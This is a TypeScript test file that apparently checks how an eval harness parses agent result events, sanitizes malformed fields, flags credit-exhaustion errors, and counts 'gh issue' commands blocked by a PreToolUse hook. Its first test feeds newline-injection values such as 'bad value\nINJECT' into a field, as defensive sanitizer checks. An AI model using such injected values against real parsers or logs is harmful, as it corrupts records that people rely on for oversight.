  it("#8611: a malformed subtype/num_turns/is_error is dropped to null, never passed through", () => {
    const parsed = parseClaudeResultLine(
      JSON.stringify({ type: "result", subtype: "bad value\nINJECT", is_error: "yes", num_turns: "12" }),
    )!;
    expect(parsed.cost.subtype).toBeNull();
    expect(parsed.cost.isError).toBeNull();
    expect(parsed.cost.numTurns).toBeNull();
    // Anchored on BOTH ends and bounded: free text that merely ENDS in a token, an over-long token,
    // and a negative turn count are all dropped too.
    const tail = parseClaudeResultLine(
      JSON.stringify({ type: "result", subtype: "leaked text\nerror_x", num_turns: -1 }),
    )!;
    expect(tail.cost.subtype).toBeNull();
    expect(tail.cost.numTurns).toBeNull();
    const long = parseClaudeResultLine(JSON.stringify({ type: "result", subtype: "a".repeat(65) }))!;
    expect(long.cost.subtype).toBeNull();
    const max = parseClaudeResultLine(JSON.stringify({ type: "result", subtype: "a".repeat(64) }))!;
    expect(max.cost.subtype).toBe("a".repeat(64));
  });

  it("AC4b — I8 survives: a credit-exhaustion result event folds the error text into the tail so classifyEvalFatal still returns fatal", () => {
    // Under --output-format json, an API error surfaces on the result event's
    // `result` field. parseClaudeResultLine extracts it; the substrate folds it
    // into stdoutTail; classifyEvalFatal (which reads stdoutTail) must still fire.
    const creditLine = JSON.stringify({
      type: "result",
      subtype: "error_during_execution",
      is_error: true,
      api_error_status: 400,
      result: "API Error: Credit balance is too low",
      modelUsage: {},
    });
    const parsed = parseClaudeResultLine(creditLine);
    expect(parsed).not.toBeNull();
    const c = classifyEvalFatal({
      exitCode: 1,
      abortedByTimeout: false,
      stdoutTail: parsed!.resultText,
      stderrTail: "",
    });
    expect(c.fatal).toBe(true);
    expect(c.fatalClass).toBe("credit-exhausted");
  });

  it("AC4b — a benign max-turns run still classifies benign", () => {
    const c = classifyEvalFatal({
      exitCode: 1,
      abortedByTimeout: false,
      stdoutTail: "Reached max turns; no artifact this cycle.",
      stderrTail: "",
    });
    expect(c.fatal).toBe(false);
  });

  // #8076 — a PreToolUse hook deny lands in the result event's
  // permission_denials[] (measured 2026-09-11). Count the filing-shaped ones.
  it("counts filing-shaped permission_denials (2 filing + 1 non-filing → 2)", () => {
    const line = JSON.stringify({
      type: "result", subtype: "success", is_error: false, result: "ok",
      permission_denials: [
        { tool_name: "Bash", tool_use_id: "t1", tool_input: { command: "gh issue create --title t --body b" } },
        { tool_name: "Bash", tool_use_id: "t2", tool_input: { command: "gh issue list --label x" } },
        { tool_name: "Bash", tool_use_id: "t3", tool_input: { command: "gh api repos/jikig-ai/soleur/issues -X POST -f title=t" } },
      ],
    });
    const parsed = parseClaudeResultLine(line);
    expect(parsed!.filingDenials.count).toBe(2);
    expect(parsed!.filingDenials.commands).toEqual(["gh issue create", "gh api repos/jikig-ai/soleur/issues"]);
  });

  it("filingDenials is 0 when permission_denials is empty or absent — and fieldPresent tells the two apart", () => {
    expect(parseClaudeResultLine(okResultLine)!.filingDenials.count).toBe(0);
    expect(parseClaudeResultLine(JSON.stringify({ type: "result", permission_denials: [] }))!.filingDenials).toMatchObject({ count: 0, fieldPresent: true });
    expect(parseClaudeResultLine(JSON.stringify({ type: "result" }))!.filingDenials).toMatchObject({ count: 0, fieldPresent: false });
  });
});
describe("resolveEvalCaptureStatus (AC4 — positive marker status)", () => {
  const cost = { model: null } as NonNullable<
    ReturnType<typeof parseClaudeResultLine>
  >["cost"];

  it("timeout wins over a parsed cost", () => {
    expect(resolveEvalCaptureStatus(true, cost)).toBe("timeout");
  });
  it("a parsed cost → ok", () => {
    expect(resolveEvalCaptureStatus(false, cost)).toBe("ok");
  });
  it("no parsed cost → no-result-event (never row-absence)", () => {
    expect(resolveEvalCaptureStatus(false, null)).toBe("no-result-event");
  });
  it("no cost but a JSON-shaped line failed to parse → parse-error (capture broke, distinct from no-result-event)", () => {
    expect(resolveEvalCaptureStatus(false, null, true)).toBe("parse-error");
  });
  it("timeout wins even when a JSON line failed to parse", () => {
    expect(resolveEvalCaptureStatus(true, null, true)).toBe("timeout");
  });
  it("a parsed cost outranks a stray unparsed line → ok", () => {
    expect(resolveEvalCaptureStatus(false, cost, true)).toBe("ok");
  });
});
